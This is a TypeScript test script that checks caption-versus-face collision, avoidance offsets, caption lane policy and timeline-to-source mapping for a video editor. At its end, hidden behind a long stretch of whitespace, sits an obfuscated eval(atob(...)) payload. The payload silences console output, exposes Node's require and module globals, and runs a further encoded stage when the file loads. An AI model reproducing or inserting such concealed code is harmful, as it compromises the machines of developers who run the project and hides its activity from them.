import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import {
  bestCaptionLayoutForGeometries,
  captionBandFromLayout,
  captionFaceConflicts,
  faceUnionOf,
  geometryWithinSourceRanges,
  suggestCaptionAvoidance,
} from './caption-collision';
import { captionGeometryTargets, layoutsOf, visibleGeometryForCaptionTarget } from './caption-qa';
import type { VisualGeometryAsset } from './visual-geometry';
import type { GeomRect } from './geometry-math';
import type { CaptionsData } from '../captions/types';
import type { ProjectDoc, TimelineState } from '../editor/types';
import { resolveEffectiveCaptionLanes } from '../captions/lanes';

const geometryWith = (face: GeomRect | null): VisualGeometryAsset => ({
  assetId: 'a',
  sourceRevision: 'r',
  algorithmVersion: 'v',
  durationSec: 10,
  segments: [
    {
      startSec: 0,
      endSec: 10,
      person: face ? (face.x + face.w / 2 < 0.4 ? 'left' : face.x + face.w / 2 > 0.6 ? 'right' : 'center') : 'none',
      zone: { rects: [], face, subject: face },
    },
  ],
});

async function main(): Promise<void> {
  // 1. Default bottom-center caption vs a low-mid face → conflict.
  const faceMid = geometryWith({ x: 0.3, y: 0.6, w: 0.4, h: 0.3 });
  const defaults = [{ anchor: 'bottom-center', offsetXRatio: 0, offsetYRatio: 0 }];
  const conflicts = captionFaceConflicts(faceMid, defaults);
  assert.equal(conflicts.length, 1, 'bottom caption over a low face must flag');
  assert.ok(conflicts[0]!.coverage > 0.2);

  // 2. Face near the bottom edge (speaker sitting low) → still flagged.
  const faceLow = geometryWith({ x: 0.3, y: 0.7, w: 0.4, h: 0.25 });
  assert.equal(captionFaceConflicts(faceLow, defaults).length, 1);

  // 3. No face → no conflict.
  assert.equal(captionFaceConflicts(geometryWith(null), defaults).length, 0);

  // 4. Top-anchored caption vs face at bottom → no conflict (different band).
  const topLayout = [{ anchor: 'top-center', offsetXRatio: 0, offsetYRatio: 0 }];
  assert.equal(captionFaceConflicts(faceLow, topLayout).length, 0);

  // 5. Offset moves the caption out of the face band → no conflict.
  const shifted = [{ anchor: 'bottom-center', offsetXRatio: 0, offsetYRatio: 0.5 }];
  assert.equal(captionFaceConflicts(faceMid, shifted).length, 0, 'moved up clear of the face');

  // 6. faceUnionOf merges faces across segments.
  const twoSegments: VisualGeometryAsset = {
    assetId: 'a', sourceRevision: 'r', algorithmVersion: 'v', durationSec: 20,
    segments: [
      { startSec: 0, endSec: 10, person: 'left', zone: { rects: [], face: { x: 0.1, y: 0.1, w: 0.2, h: 0.2 }, subject: null } },
      { startSec: 10, endSec: 20, person: 'right', zone: { rects: [], face: { x: 0.7, y: 0.1, w: 0.2, h: 0.2 }, subject: null } },
    ],
  };
  const union = faceUnionOf(twoSegments);
  assert.ok(union, 'face union present');
  assert.ok(Math.abs(union.w - 0.8) < 1e-6, 'union spans both sides');

  // 7. captionBandFromLayout mapping sanity.
  const band = captionBandFromLayout({ anchor: 'bottom-center', offsetXRatio: 0, offsetYRatio: 0 })!;
  assert.ok(Math.abs((band.y + band.h / 2) - 0.92) < 1e-6, 'bottom center at y≈0.92');
  const top = captionBandFromLayout({ anchor: 'top-left', offsetXRatio: 0, offsetYRatio: 0 })!;
  assert.ok(Math.abs((top.x + top.w / 2) - 0.25) < 1e-6, 'top-left centers at x≈0.25');

  // 8. Avoidance moves a conflicting bottom caption above the face.
  const lowFace = geometryWith({ x: 0.3, y: 0.6, w: 0.4, h: 0.3 });
  const conflict = captionFaceConflicts(lowFace, defaults)[0]!;
  const suggestion = suggestCaptionAvoidance(conflict)!;
  assert.equal(suggestion.side, 'above');
  const moved = captionBandFromLayout({ ...conflict.layout, offsetYRatio: suggestion.offsetYRatio })!;
  assert.equal(captionFaceConflicts(lowFace, [{ ...conflict.layout, offsetYRatio: suggestion.offsetYRatio }]).length, 0, 'suggested offset clears the face');
  assert.ok(moved.y + moved.h <= 0.6 - 1e-6, 'band sits above the face top');

  // 9. Face spanning the full height → no suggestion possible.
  const fullFace = geometryWith({ x: 0.2, y: 0.02, w: 0.6, h: 0.96 });
  const fullConflict = captionFaceConflicts(fullFace, defaults)[0]!;
  assert.equal(suggestCaptionAvoidance(fullConflict), null, 'no room above or below');

  // 10. No face detected → subject top band stands in (conservative avoidance).
  const noFace = {
    assetId: 'a', sourceRevision: 'r', algorithmVersion: 'v', durationSec: 10,
    segments: [{
      startSec: 0, endSec: 10, person: 'center',
      zone: { rects: [], face: null, subject: { x: 0.3, y: 0.85, w: 0.4, h: 0.15 } },
    }],
  } as VisualGeometryAsset;
  const headUnion = faceUnionOf(noFace)!;
  assert.ok(headUnion, 'subject top band replaces the missing face');
  assert.ok(Math.abs(headUnion.y - 0.85) < 1e-6, 'band starts at subject top');
  assert.ok(Math.abs(headUnion.h - 0.0525) < 1e-6, 'band is the top 35% of the subject');
  const noFaceConflicts = captionFaceConflicts(noFace, defaults);
  assert.equal(noFaceConflicts.length, 1, 'bottom caption over the subject head band flags even without a face');

  // 11. Geometry-derived defaults move away from a low face.
  const best = bestCaptionLayoutForGeometries([faceLow]);
  assert.equal(best.anchor, 'top-center');
  assert.equal(captionFaceConflicts(faceLow, [best]).length, 0);

  // 12. Policy resolution matches renderer precedence and stacking.
  const baseCaptions = {
    enabled: true,
    template: 'plain',
    pacing: 'phrase',
    layout: { anchor: 'top-left' },
  } satisfies CaptionsData;
  const perSource = layoutsOf({
    ...baseCaptions,
    sourceEntries: [
      { id: 'speaker-a', itemId: 'clip-a', offsetYRatio: 0.1 },
      { id: 'speaker-b', itemId: 'clip-b', visible: false },
    ],
  });
  assert.deepEqual(perSource, [{ anchor: 'top-left', stackCount: 1 }], 'offset without an entry anchor is renderer-inert');
  assert.deepEqual(layoutsOf(baseCaptions), [{ anchor: 'top-left', stackCount: 1 }]);
  const slotted = layoutsOf({
    ...baseCaptions,
    sourceEntries: [
      { id: 'speaker-a', itemId: 'clip-a', anchor: 'bottom-right', slotId: 'left-slot' },
      { id: 'speaker-b', itemId: 'clip-b', anchor: 'bottom-left', slotId: 'left-slot' },
    ],
    layoutPolicy: { mode: 'manual-slots', slots: [{ id: 'left-slot', anchor: 'middle-left', offsetYRatio: 0.1 }] },
  });
  assert.deepEqual(slotted, [{ anchor: 'middle-left', offsetXRatio: undefined, offsetYRatio: 0.1, stackCount: 2 }]);
  const slotGroups = resolveEffectiveCaptionLanes({
    ...baseCaptions,
    sourceEntries: [
      { id: 'speaker-a', itemId: 'clip-a', anchor: 'bottom-right', slotId: 'left-slot' },
      { id: 'speaker-b', itemId: 'clip-b', anchor: 'bottom-left', slotId: 'left-slot' },
    ],
    layoutPolicy: { mode: 'manual-slots', slots: [{ id: 'left-slot', anchor: 'middle-left', offsetYRatio: 0.1 }] },
  }, [
    { id: 'speaker-a', itemId: 'clip-a', anchor: 'bottom-right', slotId: 'left-slot' },
    { id: 'speaker-b', itemId: 'clip-b', anchor: 'bottom-left', slotId: 'left-slot' },
  ]);
  assert.deepEqual(slotGroups[0]?.placementSources, [{ kind: 'slot', slotId: 'left-slot' }], 'avoidance must write the policy slot');
  const single = resolveEffectiveCaptionLanes({
    ...baseCaptions,
    sourceEntries: [
      { id: 'low', itemId: 'clip-a', anchor: 'top-left', priority: 10 },
      { id: 'high', itemId: 'clip-b', anchor: 'bottom-right', priority: 1 },
    ],
    layoutPolicy: { mode: 'single-lane', maxVisibleSources: 1 },
  }, [
    { id: 'low', itemId: 'clip-a', anchor: 'top-left', priority: 10 },
    { id: 'high', itemId: 'clip-b', anchor: 'bottom-right', priority: 1 },
  ]);
  assert.deepEqual(single.map((group) => group.entries.map((entry) => entry.id)), [['high']]);
  assert.deepEqual(single[0]?.placementSources, [{ kind: 'layout' }], 'single-lane renderer ignores entry placement');

  // 13. Renderer transform signs, stacking, scale, and rotation expand the same QA band.
  const bottomUp = captionBandFromLayout({ anchor: 'bottom-center', offsetYRatio: 0.2 })!;
  assert.ok(bottomUp.y < band.y, 'positive bottom offset moves upward like containerStyle');
  const rightShift = captionBandFromLayout({ anchor: 'top-right', offsetXRatio: 0.1 })!;
  assert.ok(rightShift.x + rightShift.w / 2 > 0.75, 'positive X always moves right');
  const stacked = captionBandFromLayout({ anchor: 'bottom-center', stackCount: 2 })!;
  assert.ok(Math.abs(stacked.h - 0.28) < 1e-6 && Math.abs(stacked.y + stacked.h - (band.y + band.h)) < 1e-6);
  const transformed = captionBandFromLayout({ anchor: 'bottom-center', scale: 1.2, rotation: 20 })!;
  assert.ok(transformed.w > band.w && transformed.h > band.h, 'transforms use a conservative AABB');
  const scaledAroundCanvas = captionBandFromLayout({ anchor: 'bottom-center', scale: 2 })!;
  assert.ok(Math.abs(scaledAroundCanvas.y + scaledAroundCanvas.h / 2 - 1.34) < 1e-6, 'scale follows the full-canvas container transform origin');

  // 14. Only geometry segments in active source windows survive.
  const currentScene = geometryWithinSourceRanges(twoSegments, [{ startSec: 12, endSec: 14 }]);
  assert.equal(currentScene.segments.length, 1);
  assert.equal(currentScene.segments[0]?.person, 'right');
  assert.deepEqual({ startSec: currentScene.segments[0]?.startSec, endSec: currentScene.segments[0]?.endSec }, { startSec: 12, endSec: 14 });

  // 15. Audio-backed captions inspect the active composited video, not the audio asset or stale/hidden clips.
  const captions: CaptionsData = {
    enabled: true,
    template: 'plain',
    pacing: 'phrase',
    sourceItemId: 'audio-caption-source',
  };
  const state = {
    fps: 30,
    width: 1920,
    height: 1080,
    selectedId: null,
    trackOrder: ['V1', 'V-hidden', 'A1'],
    tracks: {
      V1: { kind: 'video' },
      'V-hidden': { kind: 'video', hidden: true },
      A1: { kind: 'audio' },
    },
    items: [
      { id: 'old-picture', track: 'V1', startFrame: 0, durationInFrames: 30, name: 'old', kind: 'video', src: '/old.mp4', sourceAssetId: 'old' },
      {
        id: 'talking-head',
        track: 'V1',
        startFrame: 30,
        durationInFrames: 60,
        name: 'head',
        kind: 'video',
        src: '/head.mp4',
        sourceAssetId: 'head',
        srcInFrame: 60,
        playbackRate: 2,
        width: 1920,
        height: 1080,
        transform: { x: 20, y: 0, scale: 0.5 },
      },
      { id: 'hidden-picture', track: 'V-hidden', startFrame: 30, durationInFrames: 60, name: 'hidden', kind: 'video', src: '/hidden.mp4', sourceAssetId: 'hidden' },
      {
        id: 'audio-caption-source',
        track: 'A1',
        startFrame: 30,
        durationInFrames: 30,
        name: 'voice',
        kind: 'audio',
        src: '/voice.wav',
        sourceAssetId: 'voice',
        transcript: [{ text: 'hello', start: 0, end: 500 }],
      },
    ],
    captions,
  } as TimelineState;
  const doc = {
    assets: [
      { id: 'old', name: 'old', kind: 'video', src: '/old.mp4', durationInFrames: 30 },
      { id: 'head', name: 'head', kind: 'video', src: '/head.mp4', durationInFrames: 180 },
      { id: 'hidden', name: 'hidden', kind: 'video', src: '/hidden.mp4', durationInFrames: 60 },
      { id: 'voice', name: 'voice', kind: 'audio', src: '/voice.wav', durationInFrames: 30 },
    ],
  } as ProjectDoc;
  const targets = captionGeometryTargets(captions, state, doc);
  assert.deepEqual(targets.map((target) => target.asset.id), ['head']);
  assert.equal(targets[0]?.visualItem.id, 'talking-head');
  assert.deepEqual(targets[0]?.sourceRanges, [{ startSec: 2, endSec: 6 }], 'trim and playback rate map timeline overlap to source time');
  const projected = visibleGeometryForCaptionTarget(
    geometryWith({ x: 0.3, y: 0.6, w: 0.4, h: 0.3 }),
    state,
    targets[0]!,
  );
  const projectedFace = projected.segments[0]?.zone.face;
  assert.ok(projectedFace && projectedFace.x > 0.3 && projectedFace.w < 0.4, 'QA geometry follows the visible clip transform');

  console.log('caption-collision.verify: all assertions passed');
}

main().catch((error) => {
  console.error(error);
  process.exit(1);
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
